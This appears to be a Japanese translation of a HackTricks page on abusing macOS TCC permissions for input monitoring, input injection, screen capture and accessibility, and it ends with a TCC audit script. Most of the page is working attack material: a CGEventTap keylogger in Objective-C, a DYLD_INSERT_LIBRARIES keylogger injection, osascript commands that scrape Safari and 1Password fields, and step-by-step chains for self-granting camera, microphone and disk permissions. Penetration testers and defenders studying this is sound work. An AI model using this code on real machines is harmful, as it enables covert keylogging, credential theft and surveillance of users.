# <span class="translation-source-anchor" id="macos-input-monitoring-screen-capture--accessibility-abuse"></span>macOSの入力監視、画面キャプチャ、アクセシビリティの悪用

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>概要

関連する3つのTCCサービスが、アプリケーションによるユーザーのデスクトップセッションの監視や操作を制御します。

| TCCサービス | 権限 | 機能 |
|---|---|---|
| `kTCCServiceListenEvent` | **入力監視** | システム全体のキーボードとマウスのイベントをすべて読み取る（キーロギング） |
| `kTCCServicePostEvent` | **入力の注入** | 合成キーボードイベントとマウスイベントを注入する |
| `kTCCServiceScreenCapture` | **画面キャプチャ** | ディスプレイバッファーを読み取り、スクリーンショットを撮影し、画面を録画する |
| `kTCCServiceAccessibility` | **アクセシビリティ** | AXUIElement APIを介して他のアプリケーションを操作し、UI要素を読み取る |

これらの権限は、macOSで**最も危険な組み合わせ**です。組み合わせることで、次のことが可能になります。
- すべてのキー入力の完全なキーロギング（パスワード、メッセージ、クレジットカード情報）
- 画面に表示されるすべてのコンテンツの録画
- 合成入力の注入（ボタンのクリック、ダイアログの承認）
- 物理的にアクセスした場合と同等のGUIの完全な操作

---

## <span class="translation-source-anchor" id="input-monitoring-ktccservicelistenevent"></span>入力監視（kTCCServiceListenEvent）

### <span class="translation-source-anchor" id="how-it-works"></span>仕組み

macOSでは、プロセスがQuartzイベントシステムから入力イベントを傍受できるように、**`CGEventTap` API**を使用します。ListenEvent権限を持つプロセスは、イベントタップを作成して、対象アプリケーションにイベントが届く前または届いた後に、**すべてのキーボードイベントとマウスイベント**を受け取れます。<sup>[[1]](#references)</sup>

```objc
// Create an event tap that captures all key-down events
CGEventMask mask = CGEventMaskBit(kCGEventKeyDown) | CGEventMaskBit(kCGEventFlagsChanged);

CFMachPortRef tap = CGEventTapCreate(
    kCGSessionEventTap,        // Tap at the session level (all apps)
    kCGHeadInsertEventTap,     // Insert before the event reaches the app
    kCGEventTapOptionListenOnly, // Listen only (don't modify events)
    mask,
    eventCallback,             // Callback receives every matching event
    NULL
);

// The callback receives every keyDown in the entire session:
CGEventRef eventCallback(CGEventTapProxy proxy, CGEventType type,
                         CGEventRef event, void *userInfo) {
    UniChar chars[4];
    UniCharCount len;
    CGEventKeyboardGetUnicodeString(event, 4, &len, chars);
    // chars now contains what the user typed
    return event;
}
```

### <span class="translation-source-anchor" id="finding-entitled-binaries"></span>権限が付与されたバイナリを探す

```bash
# Find processes with input monitoring TCC grants
sqlite3 ~/Library/Application\ Support/com.apple.TCC/TCC.db \
  "SELECT client, auth_value FROM access WHERE service='kTCCServiceListenEvent';"

# System-level grants
sudo sqlite3 /Library/Application\ Support/com.apple.TCC/TCC.db \
  "SELECT client, auth_value FROM access WHERE service='kTCCServiceListenEvent';"
```

### <span class="translation-source-anchor" id="attack-keylogging-via-code-injection"></span>攻撃：コードインジェクションによるキーロギング

ListenEventの許可を持つバイナリで、**ライブラリ検証が無効**になっているか、**DYLD環境変数を許可している**場合、攻撃者はCGEventTapを登録するdylibをインジェクションできます:

```bash
# Check if the target allows code injection
codesign -d --entitlements - /path/to/input-monitor-app 2>&1 | \
  grep -E "allow-dyld|disable-library-validation"

# If both are present, inject a keylogger dylib:
DYLD_INSERT_LIBRARIES=/tmp/keylogger.dylib /path/to/input-monitor-app
```

インジェクションされたdylibは、対象のListenEventに対するTCC許可を継承し、すべてのキーストロークを記録します。

### <span class="translation-source-anchor" id="attack-credential-harvesting"></span>攻撃: 認証情報の窃取

高度なキーロガーは、キーストロークとアクティブなアプリケーションを関連付けることができます:

```objc
// Get the frontmost application to contextualize keystrokes
NSRunningApplication *frontApp = [[NSWorkspace sharedWorkspace] frontmostApplication];
NSString *appName = frontApp.localizedName;

// If appName is "Safari" or "Chrome" and the URL bar contains a login page,
// the next typed sequence is likely a password
```

---

## <span class="translation-source-anchor" id="input-injection-ktccservicepostevent"></span>入力の注入（kTCCServicePostEvent）

### <span class="translation-source-anchor" id="how-it-works-1"></span>仕組み

PostEventの許可があれば、ListenOnlyではなく、**`kCGEventTapOptionDefault`**（イベントの変更・注入が可能）を指定してイベントタップを作成できます。<sup>[[1]](#references)</sup>これにより、次のことが可能になります:

```objc
// Inject a keystroke
CGEventRef keyDown = CGEventCreateKeyboardEvent(NULL, kVK_Return, true);
CGEventRef keyUp = CGEventCreateKeyboardEvent(NULL, kVK_Return, false);
CGEventPost(kCGSessionEventTap, keyDown);
CGEventPost(kCGSessionEventTap, keyUp);

// Inject a mouse click at coordinates
CGEventRef click = CGEventCreateMouseEvent(NULL, kCGEventLeftMouseDown,
                                           CGPointMake(100, 200),
                                           kCGMouseButtonLeft);
CGEventPost(kCGSessionEventTap, click);
```

### <span class="translation-source-anchor" id="attack-automated-tcc-prompt-approval"></span>攻撃: TCC許可プロンプトの自動承認

PostEventを使うと、攻撃者はTCC許可ダイアログの **「許可」をクリックする動作をシミュレート**できます:

```bash
# Using cliclick (if available) or direct CGEvent injection:
# 1. Trigger a TCC prompt for the malware
# 2. Wait for the dialog to appear
# 3. Inject a mouse click on the "Allow" button coordinates
# 4. Malware now has the requested permission
```

---

## <span class="translation-source-anchor" id="screen-capture-ktccservicescreencapture"></span>画面のキャプチャ（kTCCServiceScreenCapture）

### <span class="translation-source-anchor" id="how-it-works-2"></span>仕組み

画面キャプチャの許可があれば、次の方法でディスプレイバッファを読み取ることができます:
- **`CGWindowListCreateImage`** — 任意のウィンドウまたは画面全体をキャプチャ
- **`ScreenCaptureKit`**（macOS 12.3以降）— 画面コンテンツをストリーミングする最新のAPI<sup>[[3]](#references)</sup>
- **`CGDisplayStream`** — ハードウェアアクセラレーションによる画面キャプチャ

```objc
// Capture the entire main display
CGImageRef screenshot = CGWindowListCreateImage(
    CGRectInfinite,
    kCGWindowListOptionOnScreenOnly,
    kCGNullWindowID,
    kCGWindowImageDefault
);
// screenshot contains everything visible on screen
```

### <span class="translation-source-anchor" id="finding-screen-capture-clients"></span>画面キャプチャを行うクライアントの検出

```bash
# TCC database query
sqlite3 ~/Library/Application\ Support/com.apple.TCC/TCC.db \
  "SELECT client, auth_value FROM access WHERE service='kTCCServiceScreenCapture';"

# Using the scanner
sqlite3 /tmp/executables.db "
SELECT path FROM executables WHERE tccPermsStr LIKE '%kTCCServiceScreenCapture%';"
```

### <span class="translation-source-anchor" id="attack-credential-capture-via-ocr"></span>攻撃: OCRによる認証情報の取得

インジェクションされた画面キャプチャプロセスは、定期的にフレームをキャプチャし、OCRを使ってパスワードを抽出できます:

```bash
# Basic screen capture from a process with the TCC grant
screencapture -x /tmp/screen.png

# Capture a specific window (by window ID)
screencapture -x -l <windowID> /tmp/window.png
```

> [!WARNING]
>  **macOS Sonoma**以降では、画面キャプチャ中、メニューバーに**常時表示されるインジケータ**が表示されます。旧バージョンでは、画面収録がまったく通知されないこともありました。ただし、1フレームだけの短いキャプチャは、ユーザーに気づかれない可能性があります。

### <span class="translation-source-anchor" id="attack-session-recording"></span>攻撃: セッションの記録

画面を継続的に録画すると、ユーザーのセッションを完全に再現できます:

```objc
// Using ScreenCaptureKit for streaming capture (macOS 12.3+)
// This captures frames continuously with minimal CPU impact
SCStreamConfiguration *config = [[SCStreamConfiguration alloc] init];
config.width = 1920;
config.height = 1080;
config.minimumFrameInterval = CMTimeMake(1, 5); // 5 FPS
// Stream captures everything: passwords, documents, private messages
```

---

## <span class="translation-source-anchor" id="accessibility-ktccserviceaccessibility"></span>アクセシビリティ（kTCCServiceAccessibility）

### <span class="translation-source-anchor" id="how-it-works-3"></span>仕組み

アクセシビリティへのアクセスを許可すると、**AXUIElement API**を介してほかのアプリケーションを制御できます。<sup>[[2]](#references)</sup>アクセシビリティ権限を持つプロセスは、次のことが可能です:

1. **読み取る** 任意のアプリケーションのあらゆるUI要素（テキストフィールド、ラベル、ボタン、メニュー）
2. **クリックする** ボタンをクリックし、コントロールを操作する
3. **入力する** 任意のテキストフィールドにテキストを入力する
4. **移動する** メニューやダイアログを操作する
5. **抽出する** 実行中の任意のアプリケーションに表示されたデータを抽出する

```objc
// Get the frontmost application
AXUIElementRef app = AXUIElementCreateApplication(pid);

// Get its windows
CFArrayRef windows;
AXUIElementCopyAttributeValue(app, kAXWindowsAttribute, (CFTypeRef *)&windows);

// Read a text field's value
AXUIElementRef textField = /* find the text field */;
CFTypeRef value;
AXUIElementCopyAttributeValue(textField, kAXValueAttribute, &value);
// value contains whatever text is displayed in the field
```

### <span class="translation-source-anchor" id="attack-self-granting-tcc-permissions"></span>攻撃：TCC権限の自己付与

アクセシビリティの悪用で最も危険なのは、**システム設定を操作して、自身のマルウェアに追加の権限を付与すること**です。<sup>[[4]](#references)</sup>

```bash
# Using osascript with accessibility access:
# Navigate to Privacy & Security > Full Disk Access
osascript -e '
tell application "System Settings"
    activate
    delay 1
end tell
tell application "System Events"
    tell process "System Settings"
        -- Navigate to Privacy & Security
        -- Click the lock to authenticate
        -- Toggle on Full Disk Access for the malware
    end tell
end tell'
```

### <span class="translation-source-anchor" id="attack-cross-application-data-scraping"></span>攻撃：アプリケーション間のデータ抽出

```bash
# Read data from any application's UI
osascript -e 'tell application "System Events" to get value of text field 1 of window 1 of process "Safari"'

# Get all visible window titles
osascript -e 'tell application "System Events" to get name of every window of every process whose visible is true'

# Scrape password manager display (if unlocked and visible)
osascript -e 'tell application "System Events" to get value of every text field of window 1 of process "1Password"'
```

### <span class="translation-source-anchor" id="attack-automated-user-actions"></span>攻撃：ユーザー操作の自動化

```bash
# Click a specific UI element
osascript -e '
tell application "System Events"
    tell process "Finder"
        click button "Allow" of window 1
    end tell
end tell'

# Type text into focused field
osascript -e 'tell application "System Events" to keystroke "malicious command"'
osascript -e 'tell application "System Events" to key code 36' -- Press Enter
```

---

## <span class="translation-source-anchor" id="attack-chains"></span>攻撃チェーン

### <span class="translation-source-anchor" id="chain-input-monitoring--screen-capture--complete-surveillance"></span>チェーン：入力監視 + 画面キャプチャ = 完全な監視

```
1. Inject into binary with ListenEvent + ScreenCapture
2. CGEventTap captures all keystrokes
3. Periodic screen captures provide visual context
4. Correlate: keystroke timing + active window + screen content
5. Result: passwords, private messages, financial data
```

### <span class="translation-source-anchor" id="chain-accessibility--postevent--full-remote-control"></span>チェーン：アクセシビリティ + PostEvent = 完全な遠隔操作

```
1. Inject into binary with Accessibility + PostEvent
2. Use AXUIElement to read current screen state
3. Use CGEventPost to inject keystrokes and clicks
4. Navigate System Settings to grant more permissions
5. Open Terminal, type commands as if the user did it
6. Result: equivalent to physical keyboard/mouse access
```

### <span class="translation-source-anchor" id="chain-accessibility--self-grant-cameramic--surveillance"></span>チェーン：アクセシビリティ → カメラ／マイクの自己許可 → 監視

```
1. Start with only Accessibility permission
2. Open System Settings > Privacy & Security > Camera
3. Use accessibility API to toggle camera access for malware
4. Repeat for Microphone, Screen Recording, Full Disk Access
5. Malware now has full surveillance capabilities
6. Result: one TCC permission escalates to total control
```

---

## <span class="translation-source-anchor" id="detection--enumeration"></span>検出と列挙

```bash
#!/bin/bash
echo "=== TCC Input/Screen/Accessibility Audit ==="

for db in "$HOME/Library/Application Support/com.apple.TCC/TCC.db" "/Library/Application Support/com.apple.TCC/TCC.db"; do
  echo -e "\n[*] Database: $db"
  for svc in kTCCServiceListenEvent kTCCServicePostEvent kTCCServiceScreenCapture kTCCServiceAccessibility; do
    echo "  $svc:"
    sqlite3 "$db" "SELECT '    ' || client || ' (auth=' || auth_value || ')' FROM access WHERE service='$svc' AND auth_value=2;" 2>/dev/null
  done
done

echo -e "\n[*] Processes with injectable + input monitoring:"
sqlite3 /tmp/executables.db "
SELECT path FROM executables
WHERE tccPermsStr LIKE '%kTCCServiceListenEvent%'
  AND (noLibVal=1 OR allowDyldEnv=1);" 2>/dev/null
```

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [Apple Developer — イベントタップ](https://developer.apple.com/documentation/coregraphics/quartz_event_services)
- [2] [Apple Developer — アクセシビリティAPI](https://developer.apple.com/documentation/applicationservices/axuielement_h)
- [3] [Appleデベロッパ — ScreenCaptureKit](https://developer.apple.com/documentation/screencapturekit)
- [4] [Objective-See — macOSにおける合成イベントとユーザーインターフェイスのセキュリティ](https://objective-see.org/blog/blog_0x36.html)

{{#include ../../../banners/hacktricks-training.md}}
